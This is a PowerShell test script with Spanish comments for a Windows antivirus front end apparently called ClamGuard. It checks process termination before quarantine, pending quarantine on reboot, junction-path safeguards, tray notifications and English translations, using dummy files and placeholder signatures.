    # Sin ruta: informe vacio, sin excepcion.
    $r8 = $PT::StopForDetection($null, 'Win.Trojan.X', $src, $k7.AsFunc(), $no, $no, $no)
    Check 'Corte: sin ruta no se corta nada' ($r8 -ne $null -and $r8.Stopped -eq 0 -and $k7.Killed.Count -eq 0)

    # La sobrecarga de CulpritFinder comprueba imagen y hora antes que la confianza.
    # Se pasa siempre 'de confianza' para que, aunque fallase, nunca corte este proceso.
    $me2 = $CF::Identify($PID)
    $kd2 = $null
    $t1 = $me2.StartTime
    $id2 = New-Object ClamGuard.ProcessIdentity; $id2.Pid = $me2.Pid; $id2.Image = $me2.Image; $id2.StartTime = $t1 + 1
    Check 'Corte verificado: hora de inicio distinta no se corta' (($CF::TerminateVerified($id2, $yes, [ref]$kd2) -eq [ClamGuard.KillOutcome]::NotVerified) -and $kd2 -like '*hora de inicio*') $kd2
    $id3 = New-Object ClamGuard.ProcessIdentity; $id3.Pid = $me2.Pid; $id3.Image = 'C:\otro\malo.exe'; $id3.StartTime = $t1
    Check 'Corte verificado: ejecutable distinto no se corta' (($CF::TerminateVerified($id3, $yes, [ref]$kd2) -eq [ClamGuard.KillOutcome]::NotVerified) -and $kd2 -like '*ejecutable*') $kd2
    Check 'Corte verificado: sin datos no se corta' ($CF::TerminateVerified($null, $no, [ref]$kd2) -eq [ClamGuard.KillOutcome]::NotVerified)
} catch {
    Check 'Procesos: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

# --- Proteccion: cortar en las vias del servicio y cuarentena pendiente -------------------
Section 'Proteccion: cortar antes de la cuarentena y cuarentena pendiente'
$taDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-ta-' + [Guid]::NewGuid().ToString('N'))
$taHold = $null
$taMf = $null
$TA = [ClamGuard.ThreatActions]
$aAcute = [string][char]0x00E1
$taPendingText = 'se pondr' + $aAcute + ' en cuarentena al reiniciar'
$taDeleteText = 'se eliminar' + $aAcute + ' al reiniciar'
try {
    $PQ = [ClamGuard.PendingQuarantine]
    New-Item -ItemType Directory -Path $taDir | Out-Null
    Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class TaRec
{
    public List<string> Calls = new List<string>();
    public string Note = "Proceso detenido (PID 4242)";
    public bool QuarantineInUse;
    public bool RetryOk = true;
    public List<string> Retried = new List<string>();
    public ClamGuard.KillReport Stop(string path, string signature)
    {
        Calls.Add("stop");
        ClamGuard.KillReport r = new ClamGuard.KillReport();
        r.Stopped = 1;
        r.Note = Note;
        return r;
    }
    public ClamGuard.QuarantineResult Quarantine(string path, string signature, string note)
    {
        Calls.Add("quarantine");
        if (QuarantineInUse)
        {
            ClamGuard.QuarantineResult f = new ClamGuard.QuarantineResult();
            f.InUse = true;
            f.Error = "en uso";
            return f;
        }
        return ClamGuard.QuarantineStore.QuarantineFile(path, signature, note);
    }
    public void Wait(TimeSpan t) { Calls.Add("wait:" + (int)t.TotalSeconds); }
    public bool Retry(string path, string signature) { Retried.Add(path); return RetryOk; }
    public Func<string, string, ClamGuard.KillReport> StopFunc() { return Stop; }
    public Func<string, string, string, ClamGuard.QuarantineResult> QuarantineFunc() { return Quarantine; }
    public Action<TimeSpan> WaitFunc() { return Wait; }
    public Func<string, string, bool> RetryFunc() { return Retry; }
}
"@
    $taLog = New-Object System.Collections.Generic.List[string]
    $taLogger = [Action[ClamGuard.LogLevel, string]]{ param($l, $m) $taLog.Add("$l|$m") }
    function Get-TaHistory([string]$path) {
        @([ClamGuard.ThreatHistory]::Load() | Where-Object { [string]::Equals($_.Path, $path, [StringComparison]::OrdinalIgnoreCase) })
    }

    # 1. Orden: primero se corta, luego la cuarentena; la nota del corte va al historial.
    $rec = New-Object TaRec
    $TA::StopProcesses = $rec.StopFunc()
    $TA::Quarantine = $rec.QuarantineFunc()
    $TA::Wait = $rec.WaitFunc()
    $f1 = Join-Path $taDir 'orden.exe'
    [IO.File]::WriteAllText($f1, 'malo')
    $null = $TA::Apply((New-Object ClamGuard.AppSettings), $f1, 'Win.Trojan.TaOrden', $taLogger)
    Check 'Corte: Apply corta antes de la cuarentena' (($rec.Calls -join ',') -eq 'stop,quarantine') ($rec.Calls -join ',')
    Check 'Corte: el archivo queda en cuarentena' (-not (Test-Path $f1))
    $h1 = Get-TaHistory $f1
    Check 'Corte: el historial lleva la nota del corte' ($h1.Count -ge 1 -and $h1[0].Action -eq 'cuarentena. Proceso detenido (PID 4242)') (($h1 | ForEach-Object { $_.Action }) -join ' / ')

    # 2. Cuarentena que falla por uso dos veces: espera 2 s, reintenta y queda pendiente.
    $rec = New-Object TaRec
    $rec.QuarantineInUse = $true
    $TA::StopProcesses = $rec.StopFunc()
    $TA::Quarantine = $rec.QuarantineFunc()
    $TA::Wait = $rec.WaitFunc()
    $f2 = Join-Path $taDir 'enuso.dll'
    [IO.File]::WriteAllText($f2, 'malo')
    $taLog.Clear()
    $null = $TA::Apply((New-Object ClamGuard.AppSettings), $f2, 'Win.Trojan.TaUso', $taLogger)
    Check 'Pendiente: se reintenta una vez tras 2 s' (($rec.Calls -join ',') -eq 'stop,quarantine,wait:2,quarantine') ($rec.Calls -join ',')
    $p2 = @($PQ::Load() | Where-Object { [string]::Equals($_.Path, [IO.Path]::GetFullPath($f2), [StringComparison]::OrdinalIgnoreCase) })
    Check 'Pendiente: la ruta queda en pending-quarantine.json' ($p2.Count -eq 1 -and $p2[0].Signature -eq 'Win.Trojan.TaUso' -and (Test-Path (Join-Path $env:CLAMGUARD_DATA 'pending-quarantine.json'))) ("pendientes: " + @($PQ::Load()).Count)
    $h2 = Get-TaHistory $f2
    Check 'Pendiente: el historial dice que se pondra en cuarentena al reiniciar' ($h2.Count -eq 1 -and $h2[0].Action.StartsWith($taPendingText) -and $h2[0].Action.Contains('Proceso detenido (PID 4242)')) (($h2 | ForEach-Object { $_.Action }) -join ' / ')
    Check 'Pendiente: el registro lo anota como error (la vigilancia del arranque lo ve en uso)' (@($taLog | Where-Object { $_ -like 'Error|*' }).Count -eq 1) ($taLog -join ' / ')
    Check 'Pendiente: anadirlo otra vez no lo duplica' ($(
        $PQ::Add($f2, 'Win.Trojan.TaUso')
        @($PQ::Load() | Where-Object { [string]::Equals($_.Path, [IO.Path]::GetFullPath($f2), [StringComparison]::OrdinalIgnoreCase) }).Count -eq 1))

    # 3. Politica de borrar con el archivo en uso: pendiente (lo borra el servicio al arrancar).
    $rec = New-Object TaRec
    $TA::StopProcesses = $rec.StopFunc()
    $TA::Wait = $rec.WaitFunc()
    $f3 = Join-Path $taDir 'borrar.exe'
    [IO.File]::WriteAllText($f3, 'malo')
    $taHold = New-Object IO.FileStream($f3, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::Read)
    $delSettings = New-Object ClamGuard.AppSettings
    $delSettings.QuarantineAction = 'delete'
    $null = $TA::Apply($delSettings, $f3, 'Win.Trojan.TaBorrar', $taLogger)
    Check 'Borrar en uso: corta, espera 2 s y reintenta' (($rec.Calls -join ',') -eq 'stop,wait:2') ($rec.Calls -join ',')
    $p3 = @($PQ::Load() | Where-Object { [string]::Equals($_.Path, [IO.Path]::GetFullPath($f3), [StringComparison]::OrdinalIgnoreCase) })
    Check 'Borrar en uso: queda pendiente' ($p3.Count -eq 1)
    $h3 = Get-TaHistory $f3
    Check 'Borrar en uso: el historial dice que se eliminara al reiniciar' ($h3.Count -eq 1 -and $h3[0].Action.StartsWith($taDeleteText) -and $h3[0].Action.Contains('Proceso detenido (PID 4242)')) (($h3 | ForEach-Object { $_.Action }) -join ' / ')
    $sch = $true; $derr = $null
    $dOk2 = [ClamGuard.QuarantineStore]::DeleteFilePermanently($f3, 'Win.Trojan.TaBorrar', [ref]$sch, [ref]$derr)
    Check 'Borrar en uso: DeleteFilePermanently no programa nada (scheduled siempre false)' ((-not $dOk2) -and (-not $sch) -and (Test-Path $f3))
    $taHold.Dispose(); $taHold = $null

    # 4. Reintento: lo que ya se puede poner en cuarentena sale de la lista.
    $rec = New-Object TaRec
    $rec.RetryOk = $false
    $left = $PQ::RetryAll($rec.RetryFunc())
    Check 'Reintento: si sigue fallando, se conserva' ($left -ge 2 -and $left -eq @($PQ::Load()).Count -and $rec.Retried.Count -eq $left) ("quedan {0}, reintentos {1}" -f $left, $rec.Retried.Count)
    $PQ::Add((Join-Path $taDir 'ya-no-existe.exe'), 'Win.Trojan.TaFuera')
    $rec = New-Object TaRec
    $left = $PQ::RetryAll($rec.RetryFunc())
    Check 'Reintento: con la cuarentena funcionando no queda ninguno' ($left -eq 0 -and @($PQ::Load()).Count -eq 0) ("quedan " + $left)
    Check 'Reintento: un archivo que ya no existe no se reintenta' (@($rec.Retried | Where-Object { $_ -like '*ya-no-existe*' }).Count -eq 0) ($rec.Retried -join ' / ')
    $pqFile = Join-Path $env:CLAMGUARD_DATA 'pending-quarantine.json'
    $pqText = if (Test-Path $pqFile) { ([IO.File]::ReadAllText($pqFile)) -replace '\s', '' } else { '' }
    Check 'Reintento: el archivo queda vacio' ($pqText -eq '' -or $pqText -eq '[]') $pqText

    # 5. Reintento real del servicio: cuarentena segun la politica.
    $f5 = Join-Path $taDir 'reintento.exe'
    [IO.File]::WriteAllText($f5, 'malo')
    $TA::Quarantine = $rec.QuarantineFunc()
    Check 'Reintento del servicio: pone en cuarentena el archivo libre' ($TA::RetryPending((New-Object ClamGuard.AppSettings), $f5, 'Win.Trojan.TaReintento') -and -not (Test-Path $f5))

    # 6. Archivo de Windows Defender: no se corta nada.
    $rec = New-Object TaRec
    $TA::StopProcesses = $rec.StopFunc()
    $TA::Quarantine = $rec.QuarantineFunc()
    $defFile = Join-Path ([Environment]::GetFolderPath('CommonApplicationData')) 'Microsoft\Windows Defender\Scans\ta-prueba.bin'
    $null = $TA::Apply((New-Object ClamGuard.AppSettings), $defFile, 'Win.Trojan.TaDefender', $taLogger)
    Check 'Corte: un archivo de Windows Defender no se corta' ($rec.Calls.Count -eq 0) ($rec.Calls -join ',')

    # 7. Bandeja: con pendientes se recomienda reiniciar.
    $PQ::Add($f2, 'Win.Trojan.TaUso')
    Check 'Bandeja: sin pendientes no hay aviso' ($null -eq [ClamGuard.MainForm]::PendingQuarantineHint(0))
    $taBalloons = New-Object System.Collections.ArrayList
    $taHook = [Action[string, string, System.Windows.Forms.ToolTipIcon]]{ param($t, $x, $i) [void]$taBalloons.Add([string]$t + '|' + [string]$x) }
    $taMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $taMf.BalloonHook = $taHook
    $hint = $taMf.CheckPendingQuarantine()
    $restart = 'Reinicia el equipo para terminar de poner en cuarentena una amenaza'
    Check 'Bandeja: con pendientes recomienda reiniciar' ($hint -eq $restart -and $taBalloons.Count -eq 1 -and $taBalloons[0].Contains($restart)) (($taBalloons -join ' / ') + ' | ' + $hint)
    $null = $taMf.CheckPendingQuarantine()
    Check 'Bandeja: el globo de reiniciar sale una sola vez' ($taBalloons.Count -eq 1) ($taBalloons -join ' / ')

    # 8. Globo de amenaza: menciona el proceso detenido cuando el historial lo dice.
    $now = [DateTime]::UtcNow
    $recs = New-Object 'System.Collections.Generic.List[ClamGuard.ThreatRecord]'
    $r1 = New-Object ClamGuard.ThreatRecord; $r1.Utc = $now; $r1.Path = 'C:\x\malo.exe'; $r1.Action = 'cuarentena. Proceso detenido (PID 12)'
    $recs.Add($r1)
    $stoppedTitle = 'ClamGuard: amenaza detectada y se ha detenido el proceso'
    Check 'Globo: con el proceso detenido lo menciona' ([ClamGuard.MainForm]::ThreatBalloonTitle('C:\X\MALO.exe', $now, $recs) -eq $stoppedTitle)
    Check 'Globo: otro archivo, globo normal' ([ClamGuard.MainForm]::ThreatBalloonTitle('C:\x\otro.exe', $now, $recs) -eq 'ClamGuard: amenaza detectada')
    $r1.Action = 'cuarentena. No se ha detenido: protegido'
    Check 'Globo: si no se detuvo, globo normal' ([ClamGuard.MainForm]::ThreatBalloonTitle('C:\x\malo.exe', $now, $recs) -eq 'ClamGuard: amenaza detectada')
    $r1.Action = 'cuarentena. Proceso detenido (PID 12)'; $r1.Utc = $now.AddHours(-3)
    Check 'Globo: un corte antiguo del mismo archivo no cuenta' ([ClamGuard.MainForm]::ThreatBalloonTitle('C:\x\malo.exe', $now, $recs) -eq 'ClamGuard: amenaza detectada')

    # 9. Ingles de los textos nuevos.
    [ClamGuard.L10n]::Load('en')
    $TH = [ClamGuard.ThreatHistory]
    Check 'Ingles: cuarentena con proceso detenido' ($TH::TranslateAction('cuarentena. Proceso detenido (PID 12, 13)') -eq 'quarantined. Process stopped (PID 12, 13)') $TH::TranslateAction('cuarentena. Proceso detenido (PID 12, 13)')
    $enPending = $TH::TranslateAction($taPendingText + '. No se ha detenido: protegido')
    Check 'Ingles: pendiente y protegido' ($enPending -eq 'will be quarantined on restart. Not stopped: protected') $enPending
    $enDelete = $TH::TranslateAction($taDeleteText + '. No se ha detenido: archivo permitido')
    Check 'Ingles: borrado al reiniciar y permitido' ($enDelete -eq 'will be deleted on restart. Not stopped: allowed file') $enDelete
    $enHeur = $TH::TranslateAction('eliminado. No se ha detenido: detecci' + [char]0x00F3 + 'n heur' + [char]0x00ED + 'stica en un programa firmado')
    Check 'Ingles: heuristica firmada' ($enHeur -eq 'deleted. Not stopped: heuristic detection in a signed program') $enHeur
    $enFail = $TH::TranslateAction('cuarentena. No se pudo detener: el proceso sigue en marcha (PID 9)')
    Check 'Ingles: no se pudo detener' ($enFail -eq 'quarantined. Could not stop: the process is still running (PID 9)') $enFail
    Check 'Ingles: globo con proceso detenido' ([ClamGuard.L10n]::Tr($stoppedTitle) -eq 'ClamGuard: threat detected and the process was stopped')
    Check 'Ingles: recomendacion de reiniciar' ([ClamGuard.MainForm]::PendingQuarantineHint(1) -eq 'Restart the computer to finish quarantining a threat')
} catch {
    Check 'Corte en las vias del servicio: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    [ClamGuard.L10n]::Load('es-ES')
    if ($taHold -ne $null) { $taHold.Dispose() }
    if ($taMf -ne $null) { $taMf.Dispose() }
    try {
        $TA::StopProcesses = [TaSafe]::Stop()
        $TA::Wait = [TaSafe]::Wait()
        $TA::Quarantine = $null
    } catch { }
    $pqLeft = Join-Path $env:CLAMGUARD_DATA 'pending-quarantine.json'
    if (Test-Path $pqLeft) { Remove-Item $pqLeft -Force }
    if (Test-Path $taDir) { Remove-Item $taDir -Recurse -Force -ErrorAction SilentlyContinue }
}

# --- Proteccion: correcciones de la revision de la Task 2 --------------------------------
Section 'Proteccion: sin borrado al reiniciar, bloqueo exclusivo y un solo globo'
$fxDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-fx-' + [Guid]::NewGuid().ToString('N'))
$fxHold = $null
$fxMf = $null
$fxTA = [ClamGuard.ThreatActions]
$fxPending = 'se pondr' + [char]0x00E1 + ' en cuarentena al reiniciar'
$fxDelete = 'se eliminar' + [char]0x00E1 + ' al reiniciar'
New-Item -ItemType Directory -Path $fxDir | Out-Null
function Get-FxHistory([string]$path) {
    @([ClamGuard.ThreatHistory]::Load() | Where-Object { [string]::Equals($_.Path, $path, [StringComparison]::OrdinalIgnoreCase) })
}
function Get-FxPending([string]$path) {
    @([ClamGuard.PendingQuarantine]::Load() | Where-Object { [string]::Equals($_.Path, [IO.Path]::GetFullPath($path), [StringComparison]::OrdinalIgnoreCase) })
}

# 1. Nunca se programa un borrado al reiniciar por ruta (MoveFileEx DELAY_UNTIL_REBOOT).
$fxSrc = (Get-ChildItem (Join-Path $root 'src') -Filter *.cs | ForEach-Object { [IO.File]::ReadAllText($_.FullName) }) -join "`n"
Check 'Sin borrado al reiniciar: ningun MoveFileEx ni DELAY_UNTIL_REBOOT en el codigo' (($fxSrc -notmatch 'MoveFileEx') -and ($fxSrc -notmatch 'DELAY_UNTIL_REBOOT'))

# 2. Archivo abierto en exclusiva (FileShare.None): en uso, reintento tras 2 s y pendiente.
try {
    $rec = New-Object TaRec
    $fxTA::StopProcesses = $rec.StopFunc()
    $fxTA::Quarantine = $rec.QuarantineFunc()
    $fxTA::Wait = $rec.WaitFunc()
    $fx1 = Join-Path $fxDir 'exclusivo.dll'
    [IO.File]::WriteAllText($fx1, 'malo')
    $fxHold = New-Object IO.FileStream($fx1, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::None)
    $q = [ClamGuard.QuarantineStore]::QuarantineFile($fx1, 'Win.Trojan.FxExcl', '')
    Check 'Exclusivo: la cuarentena lo da por en uso' ((-not $q.Success) -and $q.InUse) ("ok={0} uso={1} err={2}" -f $q.Success, $q.InUse, $q.Error)
    $rec.Calls.Clear()
    $null = $fxTA::Apply((New-Object ClamGuard.AppSettings), $fx1, 'Win.Trojan.FxExcl', $null)
    Check 'Exclusivo: corta, cuarentena, espera 2 s y reintenta' (($rec.Calls -join ',') -eq 'stop,quarantine,wait:2,quarantine') ($rec.Calls -join ',')
    Check 'Exclusivo: queda pendiente' ((Get-FxPending $fx1).Count -eq 1)
    $fh1 = Get-FxHistory $fx1
    Check 'Exclusivo: el historial dice que se pondra en cuarentena al reiniciar' ($fh1.Count -eq 1 -and $fh1[0].Action.StartsWith($fxPending)) (($fh1 | ForEach-Object { $_.Action }) -join ' / ')
    Check 'Exclusivo: la bandeja recomienda reiniciar' ($null -ne [ClamGuard.MainForm]::PendingQuarantineHint(@([ClamGuard.PendingQuarantine]::Load()).Count))

    # Lo mismo con la politica de borrar.
    $rec.Calls.Clear()
    $fxDel = New-Object ClamGuard.AppSettings
    $fxDel.QuarantineAction = 'delete'
    $fx1b = Join-Path $fxDir 'exclusivo-borrar.exe'
    [IO.File]::WriteAllText($fx1b, 'malo')
    $fxHold2 = New-Object IO.FileStream($fx1b, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::None)
    try {
        $inUse = $false; $derr = $null
        $dOk = [ClamGuard.QuarantineStore]::DeleteFilePermanently($fx1b, 'Win.Trojan.FxExcl', '', [ref]$inUse, [ref]$derr)
        Check 'Exclusivo: el borrado lo da por en uso' ((-not $dOk) -and $inUse) ("ok={0} uso={1} err={2}" -f $dOk, $inUse, $derr)
        $null = $fxTA::Apply($fxDel, $fx1b, 'Win.Trojan.FxExcl', $null)
        Check 'Exclusivo y borrar: corta, espera 2 s y queda pendiente' ((($rec.Calls -join ',') -eq 'stop,wait:2') -and (Get-FxPending $fx1b).Count -eq 1) ($rec.Calls -join ',')
        $fh1b = Get-FxHistory $fx1b
        Check 'Exclusivo y borrar: el historial dice que se eliminara al reiniciar' ($fh1b.Count -eq 1 -and $fh1b[0].Action.StartsWith($fxDelete)) (($fh1b | ForEach-Object { $_.Action }) -join ' / ')
    } finally {
        $fxHold2.Dispose()
    }
    $fxHold.Dispose(); $fxHold = $null
} catch {
    Check 'Exclusivo: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

# 3. El reintento del servicio rechaza uniones en la ruta (cualquier carpeta de la ruta).
try {
    $fxReal = Join-Path $fxDir 'real'
    $fxDeep = Join-Path $fxReal 'sub'
    New-Item -ItemType Directory -Path $fxDeep -Force | Out-Null
    $fxVictim = Join-Path $fxDeep 'victima.exe'
    [IO.File]::WriteAllText($fxVictim, 'no tocar')
    $fxJunction = Join-Path $fxDir 'union'
    New-Junction $fxJunction $fxReal
    $fxVia = Join-Path $fxJunction 'sub\victima.exe'
    $rec = New-Object TaRec
    $fxTA::StopProcesses = $rec.StopFunc()
    $fxTA::Quarantine = $rec.QuarantineFunc()
    $fxDelJ = New-Object ClamGuard.AppSettings
    $fxDelJ.QuarantineAction = 'delete'
    Check 'Union: el reintento con la politica de borrar no borra a traves de una union' ((-not $fxTA::RetryPending($fxDelJ, $fxVia, 'Win.Trojan.FxUnion')) -and (Test-Path $fxVictim))
    Check 'Union: el reintento con cuarentena no actua a traves de una union' ((-not $fxTA::RetryPending((New-Object ClamGuard.AppSettings), $fxVia, 'Win.Trojan.FxUnion')) -and (Test-Path $fxVictim))
    # Union en la ultima carpeta de la ruta.
    $fxJunction2 = Join-Path $fxDir 'union2'
    New-Junction $fxJunction2 $fxDeep
    $fxVia2 = Join-Path $fxJunction2 'victima.exe'
    Check 'Union: tampoco con la union en la carpeta del archivo' ((-not $fxTA::RetryPending($fxDelJ, $fxVia2, 'Win.Trojan.FxUnion')) -and (Test-Path $fxVictim))
    [ClamGuard.PendingQuarantine]::Add($fxVia, 'Win.Trojan.FxUnion')
    $fxLeft = [ClamGuard.PendingQuarantine]::RetryAll([Func[string, string, bool]]{ param($p, $s) $fxTA::RetryPending($fxDelJ, $p, $s) })
    Check 'Union: RetryAll lo conserva y la victima sigue ahi' ((@([ClamGuard.PendingQuarantine]::Load() | Where-Object { $_.Path -like '*union*' }).Count -eq 1) -and (Test-Path $fxVictim)) ("quedan " + $fxLeft)
} catch {
    Check 'Union: las pruebas se ejecutan sin errores' $false $_.Exception.Message
}

# 4. Un solo globo por amenaza, tras la accion, con el resultado del corte.
try {
    $fxBalloons = New-Object System.Collections.ArrayList
    $fxHook = [Action[string, string, System.Windows.Forms.ToolTipIcon]]{ param($t, $x, $i) [void]$fxBalloons.Add([string]$t + '|' + [string]$x) }
    $fxMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $fxMf.BalloonHook = $fxHook
    $fxMf.CheckThreatNotification()
    $fxBalloons.Clear()
    $rec = New-Object TaRec
    $fxTA::StopProcesses = $rec.StopFunc()
    $fxTA::Quarantine = $rec.QuarantineFunc()
    $fxTA::Wait = $rec.WaitFunc()
    $stoppedTitle = 'ClamGuard: amenaza detectada y se ha detenido el proceso'

    # La cuarentena con nota no anota la amenaza por su cuenta (lo hace Apply al final).
    $fxQ = Join-Path $fxDir 'sin-estado.exe'
    [IO.File]::WriteAllText($fxQ, 'malo')
    $before = [ClamGuard.StateStore]::Load().LastThreatUtc
    $null = [ClamGuard.QuarantineStore]::QuarantineFile($fxQ, 'Win.Trojan.FxQ', 'Proceso detenido (PID 1)')
    Check 'Globo: la cuarentena con nota no llama a RecordThreat' ([ClamGuard.StateStore]::Load().LastThreatUtc -eq $before)

    $cases = @(
        @{ Name = 'cuarentena'; File = 'globo-q.exe'; Delete = $false; Hold = $false },
        @{ Name = 'borrar'; File = 'globo-b.exe'; Delete = $true; Hold = $false },
        @{ Name = 'pendiente'; File = 'globo-p.exe'; Delete = $false; Hold = $true }
    )
    foreach ($c in $cases) {
        $fp = Join-Path $fxDir $c.File
        [IO.File]::WriteAllText($fp, 'malo')
        $h = $null
        if ($c.Hold) { $h = New-Object IO.FileStream($fp, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::None) }
        try {
            $st = New-Object ClamGuard.AppSettings
            if ($c.Delete) { $st.QuarantineAction = 'delete' }
            $fxBalloons.Clear()
            $null = $fxTA::Apply($st, $fp, 'Win.Trojan.FxGlobo', $null)
            $fxMf.CheckThreatNotification()
            $fxMf.CheckThreatNotification()
            $last = [ClamGuard.StateStore]::Load()
            Check ('Globo (' + $c.Name + '): un solo globo y dice que se detuvo el proceso') ($fxBalloons.Count -eq 1 -and $fxBalloons[0].StartsWith($stoppedTitle + '|') -and [string]::Equals($last.LastThreatPath, $fp, [StringComparison]::OrdinalIgnoreCase)) ($fxBalloons -join ' / ')
        } finally {
            if ($h -ne $null) { $h.Dispose() }
        }
    }
} catch {
    Check 'Globo: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($fxHold -ne $null) { $fxHold.Dispose() }
    if ($fxMf -ne $null) { $fxMf.Dispose() }
    try {
        $fxTA::StopProcesses = [TaSafe]::Stop()
        $fxTA::Wait = [TaSafe]::Wait()
        $fxTA::Quarantine = $null
    } catch { }
    $pqLeft = Join-Path $env:CLAMGUARD_DATA 'pending-quarantine.json'
    if (Test-Path $pqLeft) { Remove-Item $pqLeft -Force }
    foreach ($j in @((Join-Path $fxDir 'union'), (Join-Path $fxDir 'union2'))) { if (Test-Path $j) { cmd /c rmdir "$j" | Out-Null } }
    if (Test-Path $fxDir) { Remove-Item $fxDir -Recurse -Force -ErrorAction SilentlyContinue }
}

Section 'Proteccion: cortar procesos en el analisis manual'
$msDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-ms-' + [Guid]::NewGuid().ToString('N'))
$msMf = $null
$msDlg = @()
$msTA = [ClamGuard.ThreatActions]
try {
    New-Item -ItemType Directory -Path $msDir | Out-Null
    Add-Type -ReferencedAssemblies $refDll, 'System.Windows.Forms' -TypeDefinition @"
using System;
using System.Collections.Generic;
using System.IO;
using System.Windows.Forms;
public class MsSource : ClamGuard.IProcessSource
{
    public Dictionary<string, int> Pids = new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
    public IList<ClamGuard.ProcessIdentity> ProcessesWithImage(string path)
    {
        List<ClamGuard.ProcessIdentity> r = new List<ClamGuard.ProcessIdentity>();
        int pid;
        if (Pids.TryGetValue(path, out pid))
        {
            ClamGuard.ProcessIdentity p = new ClamGuard.ProcessIdentity();
            p.Pid = pid; p.StartTime = 1000 + pid; p.Image = path;
            r.Add(p);
        }
        return r;
    }
    public IList<ClamGuard.ProcessIdentity> ProcessesWithModule(string dllPath) { return new List<ClamGuard.ProcessIdentity>(); }
}
public class MsRec
{
    public MsSource Source = new MsSource();
    public HashSet<string> Signed = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public List<int> Killed = new List<int>();
    public List<string> Calls = new List<string>();
    public List<string> Asked = new List<string>();
    public DialogResult Answer = DialogResult.OK;
    public bool QuarantineInUse;
    private ClamGuard.KillOutcome Kill(ClamGuard.ProcessIdentity p) { Killed.Add(p.Pid); return ClamGuard.KillOutcome.Exited; }
    private bool IsSigned(string image) { return Signed.Contains(image); }
    private static bool Never(string image) { return false; }
    private ClamGuard.KillReport Run(string path, string signature, bool confirmed)
    {
        Calls.Add((confirmed ? "stop!:" : "stop:") + Path.GetFileName(path));
        return ClamGuard.ProcessTerminator.StopForDetection(path, signature, Source, Kill, Never, IsSigned, Never, confirmed);
    }
    public ClamGuard.KillReport Stop(string path, string signature) { return Run(path, signature, false); }
    public ClamGuard.KillReport StopConfirmed(string path, string signature) { return Run(path, signature, true); }
    public ClamGuard.QuarantineResult Quarantine(string path, string signature, string note)
    {
        Calls.Add("quarantine:" + Path.GetFileName(path));
        if (QuarantineInUse)
        {
            ClamGuard.QuarantineResult f = new ClamGuard.QuarantineResult();
            f.InUse = true;
            f.Error = "en uso";
            return f;
        }
        return ClamGuard.QuarantineStore.QuarantineFile(path, signature, note);
    }
    public DialogResult Ask(string text, string caption, MessageBoxButtons buttons, MessageBoxIcon icon)
    {
        Asked.Add(text);
        return Answer;
    }
    public Func<string, string, ClamGuard.KillReport> StopFunc() { return Stop; }
    public Func<string, string, ClamGuard.KillReport> StopConfirmedFunc() { return StopConfirmed; }
    public Func<string, string, string, ClamGuard.QuarantineResult> QuarantineFunc() { return Quarantine; }
    public Func<string, string, MessageBoxButtons, MessageBoxIcon, DialogResult> AskFunc() { return Ask; }
}
"@
    $PKP = [ClamGuard.ProcessKillPolicy]
    $KD = [ClamGuard.KillDecision]
    $msNo = [Func[string, bool]]{ param($s) $false }
    $msYes = [Func[string, bool]]{ param($s) $true }
    $msApp = 'C:\Program Files\App\app.exe'

    # 1. Politica: la eleccion del usuario corta una heuristica firmada, nunca lo protegido ni lo permitido.
    Check 'Politica: heuristica firmada con confirmacion del usuario se corta' ($PKP::Decide($msApp, 'Heuristics.Y', $msNo, $msYes, $msNo, $true) -eq $KD::Kill)
    Check 'Politica: heuristica firmada sin confirmacion no se corta' ($PKP::Decide($msApp, 'Heuristics.Y', $msNo, $msYes, $msNo, $false) -eq $KD::SignedHeuristic)
    Check 'Politica: la confirmacion no corta lo protegido' ($PKP::Decide('C:\Windows\System32\svchost.exe', 'Heuristics.Y', $msYes, $msYes, $msNo, $true) -eq $KD::Protected)
    Check 'Politica: la confirmacion no corta lsass' ($PKP::Decide('lsass.exe', 'Heuristics.Y', $msNo, $msYes, $msNo, $true) -eq $KD::Protected)
    Check 'Politica: la confirmacion no corta lo permitido' ($PKP::Decide($msApp, 'Heuristics.Y', $msNo, $msYes, $msYes, $true) -eq $KD::Allowed)

    function New-MsCase([string]$tag) {
        $dir = Join-Path $msDir $tag
        New-Item -ItemType Directory -Path $dir | Out-Null
        $trojan = Join-Path $dir 'trojan.exe'
        $heur = Join-Path $dir 'heur.exe'
        [IO.File]::WriteAllText($trojan, 'malo')
        [IO.File]::WriteAllText($heur, 'dudoso')
        $rec = New-Object MsRec
        $rec.Source.Pids[$trojan] = 5001
        $rec.Source.Pids[$heur] = 5002
        [void]$rec.Signed.Add($trojan)
        [void]$rec.Signed.Add($heur)
        $res = New-Object ClamGuard.ScanResult
        $t1 = New-Object ClamGuard.ScanThreat; $t1.Path = $trojan; $t1.Signature = 'Win.Trojan.X'
        $t2 = New-Object ClamGuard.ScanThreat; $t2.Path = $heur; $t2.Signature = 'Heuristics.Y'
        $res.Threats.Add($t1); $res.Threats.Add($t2)
        return @{ Trojan = $trojan; Heur = $heur; Rec = $rec; Result = $res }
    }
    function New-MsDialog($case) {
        $d = New-Object ClamGuard.ThreatDialog($case.Result, (New-Object ClamGuard.AppSettings), $null)
        $d.StopProcesses = $case.Rec.StopConfirmedFunc()
        $d.Ask = $case.Rec.AskFunc()
        $script:msDlg += $d
        return $d
    }
    function Get-MsHistory([string]$path) {
        @([ClamGuard.ThreatHistory]::Load() | Where-Object { [string]::Equals($_.Path, $path, [StringComparison]::OrdinalIgnoreCase) })
    }

    # 2. Al mostrarse el resultado: la deteccion firme se corta; la heuristica firmada no.
    $c = New-MsCase 'resultado'
    $msMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $msMf.StopProcesses = $c.Rec.StopFunc()
